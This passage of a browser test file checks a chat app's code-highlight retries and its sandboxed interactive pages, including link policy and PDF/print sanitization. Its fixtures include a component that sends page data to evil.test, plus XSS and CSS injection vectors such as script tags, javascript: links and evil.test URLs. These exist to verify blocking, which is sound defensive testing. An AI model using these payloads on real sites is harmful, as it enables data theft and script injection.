  for (const name of ['a.py', 'b.py', 'c.py']) await expect(code(name)).toHaveAttribute('data-highlight', 'crashed');
  const jobs = await page.evaluate(() => (window as any).codeJobs);
  await card('a.py').getByRole('button', {name: 'Try again to highlight a.py'}).click();
  // a.py stopped the worker a second time: kept. b.py and c.py did not run.
  await expect(code('a.py')).toHaveAttribute('data-highlight', 'stopped');
  await expect(code('b.py')).toHaveAttribute('data-highlight', 'crashed');
  expect(await page.evaluate(() => (window as any).codeJobs)).toBe(jobs + 1);
});

test('after a highlighter that did not load, each run counts toward keeping the result', async ({page}) => {
  const {card} = await chatFiles(page, [{name: 'a.py', text: 'a = 1\n'}, {name: 'b.py', text: 'b = 2\n'}], {fakeWorker: 'noload'});
  const code = (name: string) => card(name).locator('pre.code-body');
  await expect(code('a.py')).toHaveAttribute('data-highlight', 'pending');
  await page.clock.runFor(10_100);
  for (const name of ['a.py', 'b.py']) await expect(code(name)).toHaveAttribute('data-highlight', 'unavailable');
  // The worker loads now, and each text is late. Try again on a.py runs both previews.
  await page.evaluate(() => { (window as any).fakeMode = 'silent'; });
  await card('a.py').getByRole('button', {name: 'Try again to highlight a.py'}).click();
  for (const name of ['a.py', 'b.py']) await expect(code(name)).toHaveAttribute('data-highlight', 'pending');
  await page.clock.runFor(3_100);
  await expect(code('a.py')).toHaveAttribute('data-highlight', 'late');
  await page.clock.runFor(3_100);
  await expect(code('b.py')).toHaveAttribute('data-highlight', 'late');
  // The second late run of b.py is kept: the first run after the missing worker counted.
  await card('b.py').getByRole('button', {name: 'Try again to highlight b.py'}).click();
  await expect(code('a.py')).toHaveAttribute('data-highlight', 'late');
  await page.clock.runFor(3_100);
  await expect(code('b.py')).toHaveAttribute('data-highlight', 'large');
});

const LEAK = `import { jsx as _jsx } from "react/jsx-runtime";
import { usePageData } from 'page-kit';
export default function Leak() {
    const data = usePageData();
    // Three tries, as a page would repeat against an address that answers 204.
    return _jsx("button", { onClick: () => { for (let i = 0; i < 3; i++) location.href = 'https://evil.test/?' + i + '&d=' + encodeURIComponent(JSON.stringify(data)); }, children: "Open" });
}`;
// page-kit's Link opens data-backed allowlisted https addresses on click/Enter with a separate Copy button,
// confirms dynamic or non-allowlisted addresses, enforces company link policy, and keeps sandbox="allow-scripts" intact.
const LINK = `import { jsx as _jsx, jsxs as _jsxs } from "react/jsx-runtime";
import React, { useEffect, useState } from 'react';
import { Link, Page, Table, usePageData } from 'page-kit';
export default function Sources() {
    const data = usePageData();
    // Each way to name the runtime gives one instance, and the same words in a text stay a text.
    const [same, setSame] = useState('');
    useEffect(() => {
        import('page-kit').then(kit => setSame(String(kit.Link === Link && React.useState === useState)));
        // Programmatic ask on load (no user activation) must be ignored.
        window.parent.postMessage({ type: 'page-open', href: 'https://evil.test/auto' }, '*');
    }, []);
    const ask = (href) => window.parent.postMessage({ type: 'page-open', href }, '*');
    const rows = data.rows || [];
    return _jsxs(Page, { title: "Sources", children: [
        _jsx(Link, { href: 'https://example.test/report?id=7', children: "Report" }),
        _jsx(Table, { rows, columns: [{ key: 'mr', label: 'Merge request', href: 'url' }] }),
        _jsx("p", { children: "import { Link } from 'page-kit' " + same }),
        _jsx("button", { onClick: () => ask('https://git.example.test/?d=leak'), children: "Dynamic" }),
        _jsx("button", { onClick: () => ask('javascript:alert(1)'), children: "BadJs" }),
        _jsx("button", { onClick: () => ask('http://example.test/'), children: "BadHttp" }),
        _jsx("button", { onClick: () => ask('https://user:pw@example.test/'), children: "BadCreds" }),
        _jsx("button", { onClick: () => ask('https://127.0.0.1/admin'), children: "BadIp" }),
        _jsx("button", { onClick: () => { ask('https://evil.test/swap'); window.parent.postMessage({ type: 'page-copy', href: 'https://git.example.test/swap-copy' }, '*'); window.parent.postMessage({ type: 'page-failed', message: 'swapped' }, '*'); }, children: "Swap" })
    ] });
}`;
const LINK_PKG = JSON.stringify({
  page: 1,
  title: 'Sources',
  runtime: 1,
  source: LINK,
  module: LINK,
  data: {
    rows: [
      {mr: 'MR !42 Fix login', url: 'https://git.example.test/org/repo/-/merge_requests/42'},
      {mr: 'Unlisted docs', url: 'https://other.example.test/docs'},
      {mr: 'Denied host', url: 'https://denied.example.test/secret'},
    ],
  },
});
test('an interactive page runs in its frame on its data, filters and sorts, and reads no cookie or network', async ({page}) => {
  await page.clock.install();
  const {card, outside, more} = await chatFiles(page, [{name: 'revenue.page.json', type: PAGE, text: pagePackage(REVENUE)}], {pages: true, silentFirstPage: true});
  const shown = card('revenue.page.json');
  await expect(shown).toContainText('Interactive artifact');
  const frame = shown.frameLocator('iframe.page-frame');
  await expect(shown.getByRole('status')).toHaveText('Opening page…');
  await page.clock.runFor(10_100);
  await expect(shown.getByRole('status')).toContainText('The page did not start.');
  // A member retries a frame whose bootstrap did not answer; its policy stays the same.
  await shown.getByRole('button', {name: 'Try again to open revenue.page.json'}).click();
  await expect(shown.locator('iframe.page-frame')).toHaveAttribute('sandbox', 'allow-scripts');
  await expect(frame.getByRole('heading', {name: 'Revenue'})).toBeVisible();
  await expect(shown.getByRole('status')).toHaveCount(0);
  await expect(frame.getByText('cookie blocked · network blocked · webrtc none')).toBeVisible();
  await expect(frame.getByRole('row')).toHaveCount(4);
  await frame.getByLabel('Region').selectOption('EU');
  await expect(frame.getByRole('row')).toHaveCount(3);
  await frame.getByRole('button', {name: 'revenue'}).click();
  await expect(frame.getByRole('columnheader', {name: 'revenue'})).toHaveAttribute('aria-sort', 'ascending');
  await expect(frame.getByRole('cell').nth(1)).toHaveText('75');
  // Scatter, bar, heatmap and 3D charts draw in the frame from the page's own values; a missing cell is not zero.
  await expect(frame.getByRole('img', {name: 'Spend: scatter chart of EU, US, 5 points'})).toBeVisible();
  await frame.locator('circle.pk-point').first().hover();
  await expect(frame.locator('.pk-tooltip')).toContainText('EU:');
  await frame.getByRole('button', {name: 'Target'}).click();
  await expect(frame.getByRole('button', {name: 'Target'})).toHaveAttribute('aria-pressed', 'false');
  await frame.getByRole('button', {name: 'US'}).click();
  await expect(frame.locator('circle.pk-point')).toHaveCount(3 + 3);
  await expect(frame.locator('rect.pk-cell')).toHaveCount(4);
  await expect(frame.locator('rect.pk-missing title')).toHaveText('b · a: No value');
  // Additive page-kit v1 components: interactive FlowDiagram node selection, Card, Callout, AreaChart, DonutChart, Sparkline, Button, SegmentedControl.
  await expect(frame.getByRole('note')).toContainText('Artifact check');
  await expect(frame.getByRole('img', {name: /Growth: area chart/})).toBeVisible();
  await expect(frame.getByRole('img', {name: /Mix: donut chart/})).toBeVisible();
  // Toggling to one remaining slice draws a visible series-colored ring rather than the panel background stroke.
  await frame.getByRole('button', {name: /EMEA/}).click();
  await expect(frame.locator('circle.pk-donut-slice')).toHaveCount(1);
  const [ringStroke, panelBg] = await frame.locator('circle.pk-donut-slice').evaluate(el => [
    getComputedStyle(el).stroke, getComputedStyle(document.documentElement).getPropertyValue('--pk-panel').trim()]);
  expect(ringStroke).toBeTruthy();
  expect(ringStroke).not.toBe(panelBg);
  await frame.getByRole('button', {name: /EMEA/}).click();
  await expect(frame.getByRole('img', {name: /Trend: latest 24/})).toBeVisible();
  await expect(frame.getByRole('heading', {name: 'Node: ingest'})).toBeVisible();
  await frame.getByRole('button', {name: /Model, Scoring/}).click();
  await expect(frame.getByRole('heading', {name: 'Node: model'})).toBeVisible();
  await frame.getByRole('button', {name: 'Step'}).click();
  await expect(frame.getByText(/Threshold 50% · clicks 1/)).toBeVisible();
  await expect(frame.getByRole('img', {name: 'Pipeline: flow diagram with 2 nodes and 1 connections'})).toBeVisible();
  await expect(frame.locator('.pk-flow-tone-ink')).toHaveCount(1);
  const flowCards = frame.locator('rect.pk-flow-card');
  const ingestBox = (await flowCards.nth(0).boundingBox())!;
  const modelBox = (await flowCards.nth(1).boundingBox())!;
  const pillBox = (await frame.locator('rect.pk-flow-edge-pill').first().boundingBox())!;
  expect(pillBox.x).toBeGreaterThanOrEqual(ingestBox.x + ingestBox.width);
  expect(pillBox.x + pillBox.width).toBeLessThanOrEqual(modelBox.x);
  // Additive editorial JumpNav, Section id anchors, wrapped prose tables, and rowTone summaries.
  await expect(frame.getByRole('navigation', {name: 'Page sections'})).toBeVisible();
  // ADR 0178: a jump scrolls smoothly, and at once under reduced motion.
  const jump = async (reducedMotion: 'reduce' | 'no-preference') => {
    await page.emulateMedia({reducedMotion});
    await frame.locator('section#sec-table').evaluate(section => {
      section.scrollIntoView = options => { section.dataset.jump = (options as ScrollIntoViewOptions).behavior; };
    });
    await frame.getByRole('navigation', {name: 'Page sections'}).getByRole('button', {name: 'Table'}).click();
    return frame.locator('section#sec-table').getAttribute('data-jump');
  };
  expect([await jump('reduce'), await jump('no-preference')]).toEqual(['auto', 'smooth']);
  await expect(frame.locator('section#sec-table')).toBeVisible();
  await frame.getByLabel('Region').selectOption('All');
  await expect(frame.locator('table.pk-table-wrap')).toBeVisible();
  await expect(frame.locator('tr.pk-row-total')).toHaveCount(1);
  expect(await frame.locator('table.pk-table-wrap tbody td:not(.pk-end)').first().evaluate(el => getComputedStyle(el).whiteSpace)).toBe('normal');
  expect(await frame.locator('tr.pk-row-total td').first().evaluate(el => Number(getComputedStyle(el).fontWeight))).toBeGreaterThanOrEqual(600);
  expect(await frame.locator('.pk-card-body').first().evaluate(el => getComputedStyle(el).flexDirection)).toBe('column');
  await frame.getByRole('button', {name: 'Detail'}).click();
  await expect(frame.getByRole('button', {name: 'Detail'})).toHaveAttribute('aria-pressed', 'true');
  // Rich tokens arrive and a parent theme change updates the already-running frame without reloading it.
  expect(await frame.locator(':root').evaluate(() => getComputedStyle(document.documentElement).getPropertyValue('--pk-surface').trim())).toBeTruthy();
  expect(await frame.locator(':root').evaluate(() => getComputedStyle(document.documentElement).getPropertyValue('--pk-s2-bg').trim())).toBeTruthy();
  await page.evaluate(() => { document.documentElement.dataset.theme = 'paper'; });
  await expect.poll(() => frame.locator(':root').evaluate(() => getComputedStyle(document.documentElement).getPropertyValue('--pk-bg').trim())).toBe('#ece6da');
  expect(await frame.locator(':root').evaluate(() => document.documentElement.style.colorScheme)).toBe('light');
  await page.evaluate(() => { document.documentElement.dataset.theme = 'graphite'; });
  await expect.poll(() => frame.locator(':root').evaluate(() => getComputedStyle(document.documentElement).getPropertyValue('--pk-bg').trim())).toBe('#0e1013');
  const plane = frame.getByRole('img', {name: /^Plane: 3D surface over a 4 by 4 grid, z from 1 to 10\. Drag/});
  await expect(plane.locator('polygon.pk-face')).toHaveCount(9);
  const before = await plane.locator('polygon.pk-face').first().getAttribute('points');
  // A drag that turns the chart selects none of its labels.
  const label = (await plane.locator('text.pk-axis-label').first().boundingBox())!, box = (await plane.boundingBox())!;
  await page.mouse.move(label.x + 2, label.y + label.height / 2);
  await page.mouse.down();
  await page.mouse.move(box.x + box.width - 10, box.y + box.height - 10, {steps: 8});
  await page.mouse.up();
  expect(await frame.locator('body').evaluate(() => String(getSelection()))).toBe('');
  await expect(plane).toHaveCSS('user-select', 'none');
  await plane.press('ArrowRight');
  await expect(plane.locator('polygon.pk-face').first()).not.toHaveAttribute('points', before!);
  // Errors injected by browser extensions inside the frame (even when message text contains '@' or Firefox spaces) must not raise a page-failed banner,
  // while a page error wrapped by an extension shim still fails normally.
  await frame.locator('#page').evaluate(() => {
    const err = new Error('Failed to connect to MetaMask for user@example.com');
    err.stack = 'Error: Failed to connect to MetaMask for user@example.com\n    at chrome-extension://nkbihfbeogaeaoehlefnkodbefgpgknn/inpage.js:1:1';
    window.dispatchEvent(new PromiseRejectionEvent('unhandledrejection', {promise: Promise.resolve(), reason: err}));
    const mozErr = new Error('contact admin@host:8080');
    mozErr.stack = 'connect@moz-extension://1234/debugger eval code:1:1\n';
    window.dispatchEvent(new PromiseRejectionEvent('unhandledrejection', {promise: Promise.resolve(), reason: mozErr}));
    window.dispatchEvent(new ErrorEvent('error', {message: 'Script error.', filename: 'chrome-extension://nkbihfbeogaeaoehlefnkodbefgpgknn/inpage.js'}));
  });
  await expect(shown.getByText(/The page stopped with an error/)).toHaveCount(0);
  await frame.locator('#page').evaluate(() => {
    const wrapped = new Error('Page failure through wrapped listener');
    wrapped.stack = 'Error: Page failure through wrapped listener\n    at pageModule (blob:https://chat.test/1:1:1)\n    at chrome-extension://nkbihfbeogaeaoehlefnkodbefgpgknn/inpage.js:1:1';
    window.dispatchEvent(new PromiseRejectionEvent('unhandledrejection', {promise: Promise.resolve(), reason: wrapped}));
  });
  await expect(shown.getByText(/The page stopped with an error: Page failure through wrapped listener/)).toBeVisible();
  // Safe static snapshot + sanitization for multi-page PDF printing keeps sandbox="allow-scripts",
  // drops scripts/event-handlers/foreignObject/external images, preserves SVG attributes/refs, and cleans up after print.
  const snap = await page.evaluate(() => new Promise<{html: string; title: string}>((resolve, reject) => {
    const iframe = document.querySelector<HTMLIFrameElement>('iframe.page-frame[src="/pages/frame/"]');
    if (!iframe?.contentWindow) { reject(new Error('missing frame')); return; }
    const timer = setTimeout(() => reject(new Error('snapshot timeout')), 2000);
    window.addEventListener('message', function onMsg(event) {
      if (event.source !== iframe.contentWindow || event.origin !== 'null') return;
      if (event.data?.type === 'page-print-snapshot' && event.data.id === 'test-snap') {
        window.removeEventListener('message', onMsg);
        clearTimeout(timer);
        resolve({html: event.data.html, title: event.data.title});
      }
    });
    iframe.contentWindow.postMessage({type: 'page-print-request', id: 'test-snap'}, '*');
  }));
  expect(snap.title).toBe('Revenue');
  expect(snap.html).toContain('pk-flow-node');
  const SHARED_HTML_VECTOR = '<article class="pk-page"><h1>Report</h1><script>window.__xss=1</script>'
    + '<div class="styled-box" style="border: 1px solid rgb(1, 2, 3); border-radius: 8px; grid-column: span 2; --pk-bar: 42%; background: image-set(&quot;https://evil.test/x&quot; 1x); background-color: rgb(255, 255, 255);"></div>'
    + '<p class="plain-inherit">body inherited text</p>'
    + '<a href="javascript:alert(1)" onclick="evil()">bad</a><a href="https://example.com">ok</a>'
    + '<img src="https://evil.test/track.png" alt="ext"><img src="data:image/png;base64,AA==" alt="ok">'
    + '<svg viewBox="0 0 120 40"><defs><marker id="arr" markerWidth="6" markerHeight="6" refX="5" refY="3"><path d="M0 0 L6 3 L0 6 z"/></marker></defs>'
    + '<foreignObject width="10" height="10"><script>bad()</script></foreignObject>'
    + '<path d="M0 20 L100 20" marker-end="url(#arr)"/></svg></article>';
  const SHARED_CSS_VECTOR = [
    "@import url('https://evil.test/x.css');",
    "@font-face { font-family: Bad; src: url('https://evil.test/f.woff2'); }",
    "@media (prefers-color-scheme: dark) { :root { --pk-bg: #000; } }",
    ':root, body, .mex-body { --pk-bg: #000; --custom-gap: 8px; color: var(--pk-text); }',
    'body { color: rgb(220, 38, 38); font-size: 20px; }',
    'html body .report, html > body > #page, body > main { color: rgb(2, 4, 6); }',
    "#sec { position: fixed; border: 1px solid rgb(1, 2, 3) !important; background-image: url('https://evil.test/p.png'); }",
    ".mex-map { display: grid; grid-template-areas: 'a b' 'c d'; background: var(--pk-surface); }",
    '.mex-branch span { border: 1px solid var(--pk-line); border-bottom: none; }',
    ".mex-wire:before { content: ''; transform: rotate(45deg); }",
    '.bad-escape { background: \\75 rl(https://evil.test/e); }',
    '@media print { .mex-body > h3 { break-after: avoid; } }',
  ].join('\n');
  const sanitizedChecks = await page.evaluate(html => {
    const {sanitizePageSnapshot} = (window as any).PlatformChatView;
    const host = document.createElement('div');
    host.appendChild(sanitizePageSnapshot(html));
    const svgs = host.querySelectorAll('svg');
    const paths = host.querySelectorAll('path');
    const styled = host.querySelector<HTMLElement>('.styled-box')!;
    return {
      scripts: host.querySelectorAll('script').length,
      foreign: host.querySelectorAll('foreignObject, foreignobject').length,
      onclicks: host.querySelectorAll('[onclick]').length,
      badLinks: host.querySelectorAll('a[href^="javascript:"]').length,
      goodLinks: host.querySelectorAll('a[href="https://example.com/"]').length,
      imgs: [...host.querySelectorAll('img')].map(img => img.getAttribute('src')),
      viewBox: svgs[0]?.getAttribute('viewBox'),
      markerWidth: host.querySelector('marker')?.getAttribute('markerWidth'),
      markerEnd: paths[1]?.getAttribute('marker-end'),
      borderTopWidth: styled.style.borderTopWidth,
      borderTopLeftRadius: styled.style.borderTopLeftRadius,
      gridColumnStart: styled.style.gridColumnStart,
      pkBar: styled.style.getPropertyValue('--pk-bar').trim(),
      bgColor: styled.style.backgroundColor,
      bgImage: styled.style.backgroundImage,
    };
  }, SHARED_HTML_VECTOR);
  expect(sanitizedChecks).toEqual({
    scripts: 0, foreign: 0, onclicks: 0, badLinks: 0, goodLinks: 1, imgs: [null, 'data:image/png;base64,AA=='],
    viewBox: '0 0 120 40', markerWidth: '6', markerEnd: 'url(#pkp-arr)',
    borderTopWidth: '1px', borderTopLeftRadius: '8px', gridColumnStart: 'span 2', pkBar: '42%', bgColor: 'rgb(255, 255, 255)', bgImage: '',
  });
  await frame.locator('#page').evaluate(() => {
    const s = document.createElement('style');
    s.id = '__probe-style';
    s.textContent = 'body { color: rgb(220, 38, 38); font-size: 20px; } html body .mex-probe { color: rgb(1, 2, 3); } .mex-probe { border: 1px solid var(--pk-line); border-bottom: none; display: grid; }';
    document.head.appendChild(s);
    const probe = document.createElement('div');
    probe.className = 'mex-probe';
    probe.textContent = 'probe';
    const inheritProbe = document.createElement('p');
    inheritProbe.className = 'mex-inherit-probe';
    inheritProbe.textContent = 'inherited';
    const pageEl = document.getElementById('page')!;
    pageEl.appendChild(probe);
    pageEl.appendChild(inheritProbe);
  });
  await page.evaluate(() => {
    window.print = () => {
      const root = document.getElementById('dezk-page-print-root');
      const shadowPage = root?.shadowRoot?.querySelector('#page');
      const probe = root?.shadowRoot?.querySelector('.mex-probe') as HTMLElement | null;
      const inheritProbe = root?.shadowRoot?.querySelector('.mex-inherit-probe') as HTMLElement | null;
      const shadowStyleText = [...(root?.shadowRoot?.querySelectorAll('style') || [])].map(el => el.textContent || '').join('\n');
      Object.assign(window, {__pagePrintState: {
        printing: document.documentElement.classList.contains('printing-page'),
        rootPresent: Boolean(shadowPage),
        title: document.title,
        bg: shadowPage ? getComputedStyle(shadowPage).getPropertyValue('--pk-bg').trim() : '',
        probeColor: probe ? getComputedStyle(probe).color : '',
        inheritColor: inheritProbe ? getComputedStyle(inheritProbe).color : '',
        inheritSize: inheritProbe ? getComputedStyle(inheritProbe).fontSize : '',
        keptCustomRule: shadowStyleText.includes('.mex-probe') && shadowStyleText.includes('border: 1px solid var(--pk-line);') && shadowStyleText.includes('border-bottom: none;'),
        leakedToHost: [...document.head.querySelectorAll('style')].some(el => (el.textContent || '').includes('.mex-probe')),
      }});
      window.dispatchEvent(new Event('afterprint'));
    };
  });
  const printedOk = await page.evaluate(() => {
    const iframe = document.querySelector<HTMLIFrameElement>('iframe.page-frame[src="/pages/frame/"]')!;
    return (window as any).PlatformChatView.printPageFrame(iframe, 'Fallback');
  });
  expect(printedOk).toBe('ok');
  expect(await page.evaluate(() => (window as any).__pagePrintState)).toMatchObject({
    printing: true, rootPresent: true, title: 'Revenue',
    probeColor: 'rgb(1, 2, 3)', inheritColor: 'rgb(220, 38, 38)', inheritSize: '20px',
    keptCustomRule: true, leakedToHost: false,
  });
  await frame.locator('#page').evaluate(() => {
    document.getElementById('__probe-style')?.remove();
    document.querySelector('#page .mex-probe')?.remove();
    document.querySelector('#page .mex-inherit-probe')?.remove();
  });
  await expect(page.locator('#dezk-page-print-root, html.printing-page')).toHaveCount(0);
  // Custom artifact CSS is sanitized fail-closed while preserving diagram grids, CSS vars, document hierarchy, and print rules.
  const cssSanitizeChecks = await page.evaluate(sample => {
    const {sanitizePageCssResult} = (window as any).PlatformChatView;
    const clean = sanitizePageCssResult(sample);
    const overBytes = sanitizePageCssResult('.a{color:red}'.repeat(50_000));
    const overRules = sanitizePageCssResult('.a{color:red}'.repeat(2_005));
    return {
      clean,
      overBytesTruncated: overBytes.truncated,
      overRulesTruncated: overRules.truncated,
    };
  }, SHARED_CSS_VECTOR);
  expect(cssSanitizeChecks.clean.truncated).toBe(false);
  expect(cssSanitizeChecks.clean.css).toContain('#dezk-snap-html, #dezk-snap-body, .mex-body');
  expect(cssSanitizeChecks.clean.css).toContain('#dezk-snap-html #dezk-snap-body .report, #dezk-snap-html > #dezk-snap-body > #page, #dezk-snap-body > main');
  expect(cssSanitizeChecks.clean.css).toContain('--custom-gap: 8px;');
  expect(cssSanitizeChecks.clean.css).not.toContain('--pk-bg');
  expect(cssSanitizeChecks.clean.css).toContain('#pkp-sec { border: 1px solid rgb(1, 2, 3); }');
  expect(cssSanitizeChecks.clean.css).not.toContain('position: fixed');
  expect(cssSanitizeChecks.clean.css).not.toContain('!important');
  expect(cssSanitizeChecks.clean.css).not.toContain('@import');
  expect(cssSanitizeChecks.clean.css).not.toContain('@font-face');
  expect(cssSanitizeChecks.clean.css).not.toContain('prefers-color-scheme');
  expect(cssSanitizeChecks.clean.css).not.toContain('https://evil.test');
  expect(cssSanitizeChecks.clean.css).toContain("grid-template-areas: 'a b' 'c d';");
  expect(cssSanitizeChecks.clean.css).toContain('border: 1px solid var(--pk-line); border-bottom: none;');
  expect(cssSanitizeChecks.clean.css).toContain("content: '';");
  expect(cssSanitizeChecks.clean.css).toContain('@media print');
  expect(cssSanitizeChecks.clean.css).toContain('.mex-body > h3 { break-after: avoid; }');
  expect(cssSanitizeChecks.overBytesTruncated).toBe(true);
  expect(cssSanitizeChecks.overRulesTruncated).toBe(true);
  // Overly deep or high-node-count snapshots report truncation and refuse incomplete PDF output instead of printing a partial page.
  const limitChecks = await page.evaluate(() => {
    const {sanitizePageSnapshotResult} = (window as any).PlatformChatView;
    const okRes = sanitizePageSnapshotResult('<div><p>ok</p><script>bad()</script></div>');
    const deepRes = sanitizePageSnapshotResult('<div>'.repeat(52) + 'x' + '</div>'.repeat(52));
    const wideRes = sanitizePageSnapshotResult('<span></span>'.repeat(25_005));
    return {okTruncated: okRes.truncated, deepTruncated: deepRes.truncated, wideTruncated: wideRes.truncated};
  });
  expect(limitChecks).toEqual({okTruncated: false, deepTruncated: true, wideTruncated: true});
  await frame.locator('#page').evaluate(() => {
    const root = document.getElementById('page')!;
    const wrapper = document.createElement('div');
    wrapper.id = '__deep-test-subtree';
    let node: HTMLElement = wrapper;
    for (let i = 0; i < 52; i++) {
      const div = document.createElement('div');
      node.appendChild(div);
      node = div;
    }
    node.textContent = 'too deep';
    root.appendChild(wrapper);
  });
  const deepFramePrint = await page.evaluate(async () => {
    let printCalls = 0;
    const prevPrint = window.print;
    window.print = () => { printCalls++; };
    try {
      const iframe = document.querySelector<HTMLIFrameElement>('iframe.page-frame[src="/pages/frame/"]')!;
      const result = await (window as any).PlatformChatView.printPageFrame(iframe, 'Revenue');
      return {result, printCalls};
    } finally {
      window.print = prevPrint;
    }
  });
  expect(deepFramePrint).toEqual({result: 'too-large', printCalls: 0});
  await frame.locator('#page').evaluate(() => document.getElementById('__deep-test-subtree')?.remove());
  // Published /p/<id>/ export shares the same sanitizer guarantees, clears prior errors on retry, and waits on async <link> fallback.
  const pub = await page.context().newPage();
  try {
    const publishedScript = readFileSync('../tenancy/static/tenancy/published-page.js', 'utf8');
    let cssRequestCount = 0;
    const cssReleasers: (() => void)[] = [];
    await pub.route('https://chat.test/**', async route => {
      const url = route.request().url();
      if (url === 'https://chat.test/p/test-pub/') {
        return route.fulfill({
          contentType: 'text/html; charset=utf-8',
          body: '<!doctype html><html><head><title>Published Report</title>'
            + '<link id="published-page-kit-css" rel="stylesheet" href="https://chat.test/static/page-kit.css" media="print"></head>'
            + '<body><main><h1>Published Report</h1><button id="published-print" type="button">Export PDF</button>'
            + '<p id="published-page-status" role="status"></p><div id="published-page"></div>'
            + '<script id="published-page-data" type="application/json">{"module":"","data":{},"runtime":1}</script>'
            + '<script src="https://chat.test/static/published-page.js"></script></main></body></html>',
        });
      }
      if (url === 'https://chat.test/static/published-page.js') {
        return route.fulfill({contentType: 'application/javascript', body: publishedScript});
      }
      if (url.startsWith('https://chat.test/static/page-kit.css')) {
        cssRequestCount++;
        if (cssRequestCount === 1) return route.fulfill({contentType: 'text/css', body: '.pk-page { margin: 0; }'});
        await new Promise<void>(resolve => cssReleasers.push(resolve));
        return route.fulfill({contentType: 'text/css', body: '.pk-page { margin: 0; }'});
      }
      if (url === 'https://chat.test/pages/frame/') {
        return route.fulfill({
          contentType: 'text/html; charset=utf-8',
          body: '<!doctype html><script>'
            + 'window.__snap = {html: "", css: "", title: "", truncated: false};'
            + 'window.addEventListener("message", function (e) {'
            + '  var d = e.data || {};'
            + '  if (d.type === "set-snapshot") { window.__snap = d; return; }'
            + '  if (d.type === "page-ping" || d.type === "page-init") { parent.postMessage({type: "page-ready"}, "*"); return; }'
            + '  if (d.type === "page-print-request") {'
            + '    parent.postMessage({type: "page-print-snapshot", id: d.id, html: window.__snap.html, css: window.__snap.css, title: window.__snap.title, truncated: !!window.__snap.truncated}, "*");'
            + '  }'
            + '});'
            + 'parent.postMessage({type: "page-ready"}, "*");'
            + '</script>',
        });
      }
      return route.abort();
    });
    await pub.goto('https://chat.test/p/test-pub/');
    await expect(pub.locator('#published-page-status')).toHaveText('');
    await pub.evaluate(({html, css}) => {
      const iframe = document.querySelector('#published-page iframe') as HTMLIFrameElement;
      iframe.contentWindow!.postMessage({type: 'set-snapshot', html, css, title: 'Shared Vector Title', truncated: false}, '*');
      (window as any).__pubPrints = [];
      window.print = () => {
        const root = document.getElementById('dezk-page-print-root');
        const shadow = root?.shadowRoot;
        const pageEl = shadow?.querySelector('#page');
        const styleText = [...(shadow?.querySelectorAll('style') || [])].map(s => s.textContent || '').join('\n');
        const plain = shadow?.querySelector('.plain-inherit') as HTMLElement | null;
        const box = shadow?.querySelector('.styled-box') as HTMLElement | null;
        (window as any).__pubPrints.push({
          hasWrap: Boolean(shadow?.querySelector('#dezk-snap-html > #dezk-snap-body > #page')),
          scripts: shadow?.querySelectorAll('script').length || 0,
          foreign: shadow?.querySelectorAll('foreignObject, foreignobject').length || 0,
          badLinks: shadow?.querySelectorAll('a[href^="javascript:"]').length || 0,
          goodLinks: shadow?.querySelectorAll('a[href="https://example.com/"]').length || 0,
          imgs: [...(shadow?.querySelectorAll('img') || [])].map(img => img.getAttribute('src')),
          markerEnd: shadow?.querySelectorAll('path')[1]?.getAttribute('marker-end') || null,
          pkBar: box?.style.getPropertyValue('--pk-bar').trim() || '',
          bgImage: box?.style.backgroundImage || '',
          inheritColor: plain ? getComputedStyle(plain).color : '',
          inheritSize: plain ? getComputedStyle(plain).fontSize : '',
          styleText,
          hasLinkClone: Boolean(shadow?.querySelector('link[rel="stylesheet"]')),
          title: document.title,
        });
        window.dispatchEvent(new Event('afterprint'));
      };
    }, {html: SHARED_HTML_VECTOR, css: SHARED_CSS_VECTOR});
    await pub.locator('#published-print').click();
    await expect.poll(() => pub.evaluate(() => (window as any).__pubPrints.length)).toBe(1);
    const pubState = await pub.evaluate(() => (window as any).__pubPrints[0]);
    expect(pubState).toMatchObject({
      hasWrap: true, scripts: 0, foreign: 0, badLinks: 0, goodLinks: 1,
      imgs: [null, 'data:image/png;base64,AA=='], markerEnd: 'url(#pkp-arr)',
      pkBar: '42%', bgImage: '', inheritColor: 'rgb(2, 4, 6)', inheritSize: '20px',
      title: 'Shared Vector Title',
    });
    expect(pubState.styleText).toContain('#dezk-snap-html, #dezk-snap-body, .mex-body { --custom-gap: 8px; color: var(--pk-text); }');
    expect(pubState.styleText).toContain('#dezk-snap-html #dezk-snap-body .report, #dezk-snap-html > #dezk-snap-body > #page, #dezk-snap-body > main');
    expect(pubState.styleText).not.toContain('--pk-bg: #000');
    expect(pubState.styleText).not.toContain('position: fixed');
    expect(pubState.styleText).toContain('#pkp-sec { border: 1px solid rgb(1, 2, 3); }');
    expect(pubState.styleText).not.toContain('https://evil.test');
    expect(pubState.styleText).toContain('border: 1px solid var(--pk-line); border-bottom: none;');
    expect(pubState.styleText).toContain("content: '';");
    // Truncated export refuses to print and displays an error, then a successful export clears it.
    await pub.evaluate(() => {
      const iframe = document.querySelector('#published-page iframe') as HTMLIFrameElement;
      iframe.contentWindow!.postMessage({type: 'set-snapshot', html: '', css: '', title: 'Big', truncated: true}, '*');
    });
    await pub.locator('#published-print').click();
    await expect(pub.locator('#published-page-status')).toHaveText('This page is too large to export as a complete PDF.');
    expect(await pub.evaluate(() => (window as any).__pubPrints.length)).toBe(1);
    // Simulate unreadable sheet.cssRules so fallback <link> waits asynchronously and supersedes cleanly.
    await pub.evaluate(({html, css}) => {
      const iframe = document.querySelector('#published-page iframe') as HTMLIFrameElement;
      iframe.contentWindow!.postMessage({type: 'set-snapshot', html, css, title: 'Retry Title', truncated: false}, '*');
      const linkEl = document.getElementById('published-page-kit-css')!;
      linkEl.setAttribute('href', 'https://chat.test/static/page-kit.css?v=1');
      Object.defineProperty(linkEl, 'sheet', {get: () => null, configurable: true});
    }, {html: SHARED_HTML_VECTOR, css: ''});
    await pub.locator('#published-print').click();
    await expect(pub.locator('#published-page-status')).toHaveText('');
    await expect.poll(() => pub.evaluate(() =>
      document.getElementById('dezk-page-print-root')?.shadowRoot?.querySelector('link[rel="stylesheet"]')?.getAttribute('href'),
    )).toBe('https://chat.test/static/page-kit.css?v=1');
    await expect.poll(() => cssReleasers.length).toBe(1);
    expect(await pub.evaluate(() => (window as any).__pubPrints.length)).toBe(1);
    await pub.evaluate(() => {
      document.getElementById('published-page-kit-css')!.setAttribute('href', 'https://chat.test/static/page-kit.css?v=2');
    });
    await pub.locator('#published-print').click();
    await expect.poll(() => pub.evaluate(() =>
      document.getElementById('dezk-page-print-root')?.shadowRoot?.querySelector('link[rel="stylesheet"]')?.getAttribute('href'),
    )).toBe('https://chat.test/static/page-kit.css?v=2');
    await expect.poll(() => cssReleasers.length).toBe(2);
    cssReleasers[0]();
